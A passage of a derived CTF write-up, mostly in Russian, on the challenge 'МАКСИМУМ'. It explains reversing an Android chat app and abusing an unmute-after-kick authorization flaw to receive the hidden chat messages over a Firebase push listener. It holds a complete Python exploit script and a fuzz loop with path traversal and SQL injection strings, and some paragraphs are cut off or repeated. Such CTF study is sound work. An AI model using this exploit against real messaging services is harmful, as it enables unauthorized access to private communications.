# МАКСИМУМ

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-37109172AA485FDA`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: maximum/README.md
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/maximum/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

В походе важна надёжная связь между участниками, и она должна работать хорошо не только на парковке, но и в процессе восхождения. К счастью, вышло новое приложение MAXIMUM, которое будет ловить даже на самом пике горы. В честь выхода приложения запущена масштабная рекламная кампания, в рамках которой планируется поход. Чтобы попасть в этот поход, нужно добавиться в чат, где будут объявлены оргмоменты и точка сбора. Однако, из-за колоссального наплыва желающих установить приложение, было принято решение ограничить количество участников похода, поэтому число участников чата ограничили 50, новых автоматически исключают. Вы очень хотите попасть в поход, и если вы придёте на точку сбора, вас точн

## Concept

В походе важна надёжная связь между участниками, и она должна работать хорошо не только на парковке, но и в процессе восхождения. К счастью, вышло новое приложение MAXIMUM, которое будет ловить даже на самом пике горы. В честь выхода приложения запущена масштабная рекламная кампания, в рамках которой планируется поход. Чтобы попасть в этот поход, нужно добавиться в чат, где будут объявлены оргмоменты и точка сбора. Однако, из-за колоссального наплыва желающих установить приложение, было принято решение ограничить количество участников похода, поэтому число участников чата ограничили 50, новых автоматически исключают. Вы очень хотите попасть в поход, и если вы придёте на точку сбора, вас точн

## Objective

Reproduce the documented solution for МАКСИМУМ and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Анализ системы
- Самодостаточный эксплоит
- Где мы застряли на ивенте

## Tools

python, jadx, frida

## Phases

### analysis: Анализ системы

APK декомпилируется через jadx без обфускации. В клиенте и манифесте сразу видны два отдельных канала: HTTP API: Push-канал — Firebase Cloud Messaging. Это и есть ключ к задаче: в AndroidManifest.xml зарегистрирован FirebaseMessagingService, в ресурсах лежит google-services.json с проектным application_id/api_key, а сам сервис в коде разбирает входящие push'ы по полю type со значениями message и kicked. То есть сообщения чата приходят клиенту не запросом GET /messages, а через FCM-stream. Deep-l

**Expected:** POST /api/register
POST /api/login
PUT  /api/users/me/fcm-token
GET  /api/chats
GET  /api/chats/{chatId}/messages
POST /api/chats/{chatId}/join
POST /api/chats/{chatId}/messages
POST /api/chats/{chatId}/mute
POST /api/chats/{chatId}/unmute
POST /api/chats/dm

### analysis: Самодостаточный эксплоит

После /unmute через несколько десятков секунд по MCS-стриму прилетает:

```python
import json, queue, socket, ssl, threading, time, urllib.request, uuid

from push_receiver import push_receiver as pr
from push_receiver.mcs_pb2 import DataMessageStanza, HeartbeatAck, HeartbeatPing, LoginRequest
import fcm_android_probe  # хелпер: создаёт реальный FCM-токен под проект из google-services.json

BACKEND = "https://maximum-stagp33g.alfactf.ru"
INVITE  = "ffa1b2c3-d4e5-f6a7-8b90-c123d456e789"

def http(method, path, body=None, token=<REDACTED_SECRET>
    headers = {"User-Agent": "MAXIMUM/1.0"}
    data = None
    if body is not None:
        data = json.dumps(body, ensure_ascii=False).encode()
        headers["Content-Type"] = "application/json"
    if token:
        <REDACTED_SECRET>"Authorization"] = "Bearer " + token
    req = urllib.request.Request(BACKEND + path, data=data, headers=headers, method=method)
    with urllib.request.urlopen(req, timeout=25) as resp:
        text = resp.read().decode("utf-8", "replace")
        return resp.status, (json.loads(text) if text else None)

def listen(creds, outq):
    pr.gcm_check_in(**creds["gcm"])
    sock = socket.create_connection(("mtalk.google.com", 5228), timeout=25)
    sock.settimeout(10)
    stream = ssl.create_default_context().wrap_socket(sock, server_hostname="mtalk.google.com")

    req = LoginRequest()
    req.adaptive_heartbeat = False
    req.auth_service = 2
    req.auth_token = creds["gcm"]["securityToken"]
    req.id = "android-35"
    req.domain = "mcs.android.com"
    req.device_id = "android-%x" % int(creds["gcm"]["androidId"])
    req.network_type = 1
    req.resource = creds["gcm"]["androidId"]
    req.user = creds["gcm"]["androidId"]
    req.use_rmq2 = True
    req.setting.add(name="new_vc", value="1")
    pr.__send(stream, req)
    pr.__recv(stream, first=True)

    while True:
        try:
            pkt = pr.__recv(stream)
        except socket.timeout:
            continue
        if isinstance(pkt, HeartbeatPing):
            pr.__send(stream, HeartbeatAck())
            continue
        if isinstance(pkt, DataMessageStanza):
            outq.put({x.key: x.value for x in pkt.app_data})

# 1. register
username = "ateam_" + uuid.uuid4().hex[:12]
_, body = http("POST", "/api/register", {"username": username, "password": "x" * 16})
token = <REDACTED_SECRET>"token"]

# 2. get real FCM credentials and bind them
creds = fcm_android_probe.create_fcm_token()
http("PUT", "/api/users/me/fcm-token", {"fcm_token": creds["fcm_token"]}, token)

# 3. start FCM listener
events = queue.Queue()
threading.Thread(target=listen, args=(creds, events), daemon=True).start()
time.sleep(5)

# 4. join invite → ghost chat
_, chat = http("POST", f"/api/chats/{INVITE}/join", token=<REDACTED_SECRET>
chat_id = chat["id"]

# 5. wait for kick to settle (is_kicked=1, is_muted=1)
while True:
    _, chats = http("GET", "/api/chats", token=<REDACTED_SECRET>
    me_chat = next(c for c in chats if c["id"] == chat_id)
    if me_chat.get("is_kicked") == 1 and me_chat.get("is_muted") == 1:
        break
    time.sleep(2)

# 6. IDOR: unmute the dead ghost subscription
http("POST", f"/api/chats/{chat_id}/unmute", token=<REDACTED_SECRET>

# 7. coords push arrives over FCM
while True:
    event = events.get()
    text = event.get("text") or event.get("gcm.notification.body") or ""
    if "alfa{" in text:
        print(text)
        break
```

**Expected:** координаты точки сборки: <REDACTED_FLAG>

### analysis: Где мы застряли на ивенте

Полный реверс APK дал нам и API-эндпоинты, и идею unmute, и понимание ghost-чата — мы написали 29 итераций solve-скриптов (solve12_unmute.py, solve14_unmute_wait.py, solve20_pre_unmute.py и т.д.) и угадали правильную дыру (/unmute после kick'а). Но вместо того, чтобы поднять FCM-listener, мы поллили GET /api/chats/{id}/messages — а HTTP-канал после kick'а всегда отвечает 403. Корутины с поллингом честно работали по две минуты после unmute и видели пустоту. В одном из ранних скриптов (solve11_rej

```python
for tok in ["xxx", "abc/topics/chat_real", json.dumps({"x":"y"}), "../../etc/passwd", "'; DROP TABLE--"]:
    rr = s.put(f"{BASE}/api/users/me/fcm-token", json={"fcm_token": tok})
```

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `maximum/README.md`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/maximum/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
